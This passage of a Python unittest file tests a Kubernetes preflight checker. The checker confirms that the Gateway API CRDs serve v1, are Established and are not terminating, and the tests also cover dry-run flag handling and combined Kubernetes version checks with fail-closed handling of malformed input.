        crds_dir = preflight.REPO_ROOT / "deploy" / "throwaway-host" / "crds"
        real_items = []
        for fname in (
            "gateway-api-gateways.yaml",
            "gateway-api-gatewayclasses.yaml",
            "gateway-api-tlsroutes.yaml",
        ):
            crd_obj = yaml.safe_load((crds_dir / fname).read_text(encoding="utf-8"))
            crd_obj["status"] = {"conditions": [{"type": "Established", "status": "True"}]}
            real_items.append(crd_obj)
        real_outcome = preflight.evaluate_gateway_api_crds({"apiVersion": "v1", "kind": "List", "items": real_items})
        self.assertEqual(real_outcome.status, "PASS", real_outcome.detail)

    def test_gateway_api_crds_tlsroute_alpha_only_without_v1_fails_with_remediation(self) -> None:
        alpha_only_cases = [
            ("v1alpha2-only", ("v1alpha2",), ()),
            ("v1alpha3-only", ("v1alpha3",), ()),
            ("v1alpha2-and-v1alpha3", ("v1alpha2", "v1alpha3"), ()),
            ("v1-unserved-with-v1alpha3", ("v1alpha3",), ("v1",)),
        ]
        for label, served, unserved in alpha_only_cases:
            with self.subTest(case=label):
                payload = self._make_gateway_crd_list(
                    gateway_versions=("v1",),
                    gatewayclass_versions=("v1",),
                    tlsroute_versions=served,
                    tlsroute_unserved_versions=unserved,
                    channel="experimental",
                    bundle_version="v1.4.0",
                )
                buf = io.StringIO()
                with contextlib.redirect_stdout(buf):
                    rc = preflight.main(
                        ["--check-gateway-api-crds", "--json"],
                        runner=lambda _argv, body=json.dumps(payload): preflight.CommandResult(
                            0, body, ""
                        ),
                    )
                self.assertEqual(rc, 1)
                report = json.loads(buf.getvalue())
                self.assertEqual(report["check"]["id"], preflight.GATEWAY_API_CRDS_CHECK_ID)
                self.assertEqual(report["check"]["status"], "FAIL")
                detail = report["check"]["detail"]
                self.assertIn("tlsroutes.gateway.networking.k8s.io does not serve v1", detail)
                self.assertIn("Remediation:", detail)
                self.assertIn("Gateway API >= 1.5", detail)
                self.assertIn("Standard or Experimental", detail)

        # Text output mode also reports [FAIL] cleanly with remediation.
        alpha_text_payload = self._make_gateway_crd_list(
            tlsroute_versions=("v1alpha2", "v1alpha3"),
            channel="experimental",
            bundle_version="v1.4.0",
        )
        buf_fail_text = io.StringIO()
        with contextlib.redirect_stdout(buf_fail_text):
            rc_fail_text = preflight.main(
                ["--check-gateway-api-crds"],
                runner=lambda _argv: preflight.CommandResult(0, json.dumps(alpha_text_payload), ""),
            )
        self.assertEqual(rc_fail_text, 1)
        self.assertIn("[FAIL] gateway-api-crds:", buf_fail_text.getvalue())
        self.assertIn("Remediation:", buf_fail_text.getvalue())

    def test_gateway_api_crds_missing_not_established_terminating_and_malformed_fail_closed(
        self,
    ) -> None:
        # kubectl error (e.g., NotFound on TLSRoute CRD).
        not_found = preflight.check_gateway_api_crds(
            lambda _argv: preflight.CommandResult(
                1,
                "",
                'Error from server (NotFound): customresourcedefinitions.apiextensions.k8s.io '
                '"tlsroutes.gateway.networking.k8s.io" not found',
            )
        )
        self.assertEqual(not_found.status, "FAIL")
        self.assertIn("Remediation:", not_found.detail)

        # Missing one required CRD in List response.
        partial = self._make_gateway_crd_list()
        partial["items"] = partial["items"][:2]
        missing_outcome = preflight.evaluate_gateway_api_crds(partial)
        self.assertEqual(missing_outcome.status, "FAIL")
        self.assertIn("tlsroutes.gateway.networking.k8s.io", missing_outcome.detail)
        self.assertIn("Remediation:", missing_outcome.detail)

        # Not Established=True (False, Unknown, missing, non-string bool True) or Terminating=True.
        for bad_established in ("False", "Unknown", None, True):
            with self.subTest(established=bad_established):
                payload = self._make_gateway_crd_list()
                payload["items"][2] = self._make_crd(
                    "tlsroutes.gateway.networking.k8s.io",
                    served_versions=("v1",),
                    established=bad_established,
                )
                outcome = preflight.evaluate_gateway_api_crds(payload)
                self.assertEqual(outcome.status, "FAIL")
                self.assertIn("Established=True", outcome.detail)

        terminating_payload = self._make_gateway_crd_list()
        terminating_payload["items"][0] = self._make_crd(
            "gateways.gateway.networking.k8s.io",
            served_versions=("v1",),
            established="True",
            terminating="True",
        )
        terminating_outcome = preflight.evaluate_gateway_api_crds(terminating_payload)
        self.assertEqual(terminating_outcome.status, "FAIL")
        self.assertIn("Terminating=True", terminating_outcome.detail)

        # Non-False Terminating statuses (Unknown, JSON bool True, duplicates) and deletionTimestamp fail closed.
        for bad_term_conds in (
            [
                {"type": "Established", "status": "True"},
                {"type": "Terminating", "status": "Unknown"},
            ],
            [
                {"type": "Established", "status": "True"},
                {"type": "Terminating", "status": True},
            ],
            [
                {"type": "Established", "status": "True"},
                {"type": "Terminating", "status": "False"},
                {"type": "Terminating", "status": "Unknown"},
            ],
            [
                {"type": "Established", "status": "True"},
                {"type": "Terminating", "status": "False"},
                {"type": "Terminating", "status": "False"},
            ],
        ):
            with self.subTest(bad_terminating=bad_term_conds):
                bad_term_payload = self._make_gateway_crd_list()
                bad_term_payload["items"][0]["status"]["conditions"] = bad_term_conds
                outcome = preflight.evaluate_gateway_api_crds(bad_term_payload)
                self.assertEqual(outcome.status, "FAIL")
                self.assertIn("Terminating", outcome.detail)

        deleting_payload = self._make_gateway_crd_list()
        deleting_payload["items"][2]["metadata"]["deletionTimestamp"] = "2026-11-24T20:00:00Z"
        deleting_outcome = preflight.evaluate_gateway_api_crds(deleting_payload)
        self.assertEqual(deleting_outcome.status, "FAIL")
        self.assertIn("deletionTimestamp", deleting_outcome.detail)

        # Gateway or GatewayClass CRD lacking v1 (only v1beta1 served) or not Established fails closed.
        gw_beta_only = self._make_gateway_crd_list(gateway_versions=("v1beta1",))
        gw_outcome = preflight.evaluate_gateway_api_crds(gw_beta_only)
        self.assertEqual(gw_outcome.status, "FAIL")
        self.assertIn("gateways.gateway.networking.k8s.io does not serve v1", gw_outcome.detail)

        gwc_beta_only = self._make_gateway_crd_list(gatewayclass_versions=("v1beta1",))
        gwc_outcome = preflight.evaluate_gateway_api_crds(gwc_beta_only)
        self.assertEqual(gwc_outcome.status, "FAIL")
        self.assertIn(
            "gatewayclasses.gateway.networking.k8s.io does not serve v1",
            gwc_outcome.detail,
        )

        gwc_unestablished = self._make_gateway_crd_list()
        gwc_unestablished["items"][1] = self._make_crd(
            "gatewayclasses.gateway.networking.k8s.io",
            served_versions=("v1",),
            established="False",
        )
        gwc_unestablished_outcome = preflight.evaluate_gateway_api_crds(gwc_unestablished)
        self.assertEqual(gwc_unestablished_outcome.status, "FAIL")
        self.assertIn("gatewayclasses.gateway.networking.k8s.io is not Established=True", gwc_unestablished_outcome.detail)

        # Ordered multi-condition status with Established=True after NamesAccepted/Terminating=False passes,
        # while duplicate Established conditions or non-dict condition entries fail closed.
        ordered_conditions = self._make_gateway_crd_list()
        ordered_conditions["items"][2]["status"]["conditions"] = [
            {"type": "NamesAccepted", "status": "True"},
            {"type": "Terminating", "status": "False"},
            {"type": "Established", "status": "True"},
        ]
        self.assertEqual(preflight.evaluate_gateway_api_crds(ordered_conditions).status, "PASS")

        for dup_conds in (
            [
                {"type": "Established", "status": "True"},
                {"type": "Established", "status": "True"},
            ],
            [
                {"type": "Established", "status": "False"},
                {"type": "Established", "status": "True"},
            ],
        ):
            with self.subTest(dup_established=dup_conds):
                dup_cond_payload = self._make_gateway_crd_list()
                dup_cond_payload["items"][2]["status"]["conditions"] = dup_conds
                outcome = preflight.evaluate_gateway_api_crds(dup_cond_payload)
                self.assertEqual(outcome.status, "FAIL")
                self.assertIn("Established=True", outcome.detail)

        malformed_cond_payload = self._make_gateway_crd_list()
        malformed_cond_payload["items"][2]["status"]["conditions"] = [
            None,
            {"type": "Established", "status": "True"},
        ]
        malformed_cond_outcome = preflight.evaluate_gateway_api_crds(malformed_cond_payload)
        self.assertEqual(malformed_cond_outcome.status, "FAIL")
        self.assertIn("malformed status.conditions", malformed_cond_outcome.detail)

        # Duplicate / contradictory spec.versions entries and whitespace-padded version names fail closed.
        for bad_versions, expected_msg in (
            (
                [{"name": "v1", "served": True}, {"name": "v1", "served": False}],
                "duplicate spec.versions",
            ),
            (
                [{"name": "v1", "served": True}, {"name": "v1", "served": True}],
                "duplicate spec.versions",
            ),
            (
                [{"name": "v1", "served": True}, {"name": " v1alpha3 ", "served": True}],
                "malformed spec.versions",
            ),
        ):
            with self.subTest(bad_versions=bad_versions):
                bad_ver_payload = self._make_gateway_crd_list()
                bad_ver_payload["items"][2]["spec"]["versions"] = bad_versions
                outcome = preflight.evaluate_gateway_api_crds(bad_ver_payload)
                self.assertEqual(outcome.status, "FAIL")
                self.assertIn(expected_msg, outcome.detail)

        # Wrong spec.group fails closed.
        wrong_group = self._make_gateway_crd_list()
        wrong_group["items"][2]["spec"]["group"] = "other.example.invalid"
        self.assertEqual(preflight.evaluate_gateway_api_crds(wrong_group).status, "FAIL")

        # Duplicate CRD entries fail closed.
        dup_payload = self._make_gateway_crd_list()
        dup_payload["items"].append(copy.deepcopy(dup_payload["items"][0]))
        self.assertEqual(preflight.evaluate_gateway_api_crds(dup_payload).status, "FAIL")

        # Malformed or null JSON payloads fail closed cleanly without exceptions.
        bad_raw_payloads = [
            "null",
            "[]",
            "{}",
            json.dumps({"items": None}),
            json.dumps({"items": [None]}),
            json.dumps({"items": [{"metadata": None}]}),
            json.dumps({"items": [{"metadata": {"name": ""}}]}),
            json.dumps(
                {
                    "items": [
                        self._make_crd("gateways.gateway.networking.k8s.io"),
                        self._make_crd("gatewayclasses.gateway.networking.k8s.io"),
                        {
                            "metadata": {"name": "tlsroutes.gateway.networking.k8s.io"},
                            "spec": {
                                "group": "gateway.networking.k8s.io",
                                "versions": [{"name": "v1", "served": "true"}],
                            },
                            "status": {"conditions": [{"type": "Established", "status": "True"}]},
                        },
                    ]
                }
            ),
            "not-json",
        ]
        for raw in bad_raw_payloads:
            with self.subTest(payload=raw):
                outcome = preflight.check_gateway_api_crds(
                    lambda _argv, out=raw: preflight.CommandResult(0, out, "")
                )
                self.assertEqual(outcome.status, "FAIL")
                self.assertIn("Remediation:", outcome.detail)

    def test_preflight_cli_dry_run_rejects_live_check_flags_without_running_kubectl(self) -> None:
        calls: list[list[str]] = []

        def _forbid_runner(argv: Sequence[str]) -> preflight.CommandResult:
            calls.append(list(argv))
            return preflight.CommandResult(0, "{}", "")

        for flags in (
            ["--dry-run", "--check-gateway-api-crds"],
            ["--dry-run", "--check-k8s-version"],
            ["--dry-run", "--check-k8s-version", "--check-gateway-api-crds"],
        ):
            with self.subTest(flags=flags):
                stderr_buf = io.StringIO()
                with contextlib.redirect_stderr(stderr_buf):
                    with self.assertRaises(SystemExit) as cm:
                        preflight.main(flags, runner=_forbid_runner)
                self.assertEqual(cm.exception.code, 2)
                self.assertIn("--dry-run cannot be combined", stderr_buf.getvalue())
        self.assertEqual(calls, [], "live runner must never be invoked when --dry-run is set")

    def test_preflight_cli_combined_k8s_version_and_gateway_api_crds(self) -> None:
        supported = preflight.load_k8s_version_window()
        in_window = supported[0]
        outside_window = (in_window[0], in_window[1] - 1)
        good_crds = self._make_gateway_crd_list(channel="standard", bundle_version="v1.6.0")
        alpha_only_crds = self._make_gateway_crd_list(
            tlsroute_versions=("v1alpha2", "v1alpha3"),
            channel="experimental",
            bundle_version="v1.4.0",
        )

        def _make_combined_runner(
            k8s_ver: tuple[int, int], crd_payload: dict[str, Any]
        ) -> preflight.CommandRunner:
            def _runner(argv: Sequence[str]) -> preflight.CommandResult:
                self.assertEqual(preflight.validate_readonly_tokens(argv), [])
                if "--raw" in argv:
                    return preflight.CommandResult(
                        0,
                        json.dumps(
                            {
                                "major": str(k8s_ver[0]),
                                "minor": str(k8s_ver[1]),
                                "gitVersion": f"v{k8s_ver[0]}.{k8s_ver[1]}.0",
                            }
                        ),
                        "",
                    )
                return preflight.CommandResult(0, json.dumps(crd_payload), "")

            return _runner

        # Both pass (JSON and text).
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = preflight.main(
                ["--check-k8s-version", "--check-gateway-api-crds", "--json"],
                runner=_make_combined_runner(in_window, good_crds),
            )
        self.assertEqual(rc, 0, buf.getvalue())
        report = json.loads(buf.getvalue())
        self.assertEqual(report["mode"], "live-checks")
        self.assertEqual(
            [(c["id"], c["status"]) for c in report["checks"]],
            [("k8s-version-window", "PASS"), ("gateway-api-crds", "PASS")],
        )

        buf_text = io.StringIO()
        with contextlib.redirect_stdout(buf_text):
            rc_text = preflight.main(
                ["--check-k8s-version", "--check-gateway-api-crds"],
                runner=_make_combined_runner(in_window, good_crds),
            )
        self.assertEqual(rc_text, 0, buf_text.getvalue())
        self.assertIn("[PASS] k8s-version-window:", buf_text.getvalue())
        self.assertIn("[PASS] gateway-api-crds:", buf_text.getvalue())

        # Partial failure (k8s passes, Gateway API CRDs alpha-only fails) exits 1.
        buf_partial = io.StringIO()
        with contextlib.redirect_stdout(buf_partial):
            rc_partial = preflight.main(
                ["--check-k8s-version", "--check-gateway-api-crds", "--json"],
                runner=_make_combined_runner(in_window, alpha_only_crds),
            )
        self.assertEqual(rc_partial, 1, buf_partial.getvalue())
        partial_report = json.loads(buf_partial.getvalue())
        self.assertEqual(partial_report["mode"], "live-checks")
        self.assertEqual(
            [(c["id"], c["status"]) for c in partial_report["checks"]],
            [("k8s-version-window", "PASS"), ("gateway-api-crds", "FAIL")],
        )

        # Partial failure (k8s outside window fails, Gateway API CRDs pass) exits 1.
        buf_k8s_fail = io.StringIO()
        with contextlib.redirect_stdout(buf_k8s_fail):
            rc_k8s_fail = preflight.main(
                ["--check-k8s-version", "--check-gateway-api-crds", "--json"],
                runner=_make_combined_runner(outside_window, good_crds),
            )
        self.assertEqual(rc_k8s_fail, 1, buf_k8s_fail.getvalue())
        k8s_fail_report = json.loads(buf_k8s_fail.getvalue())
        self.assertEqual(k8s_fail_report["mode"], "live-checks")
        self.assertEqual(
            [(c["id"], c["status"]) for c in k8s_fail_report["checks"]],
            [("k8s-version-window", "FAIL"), ("gateway-api-crds", "PASS")],
        )


if __name__ == "__main__":
    unittest.main()
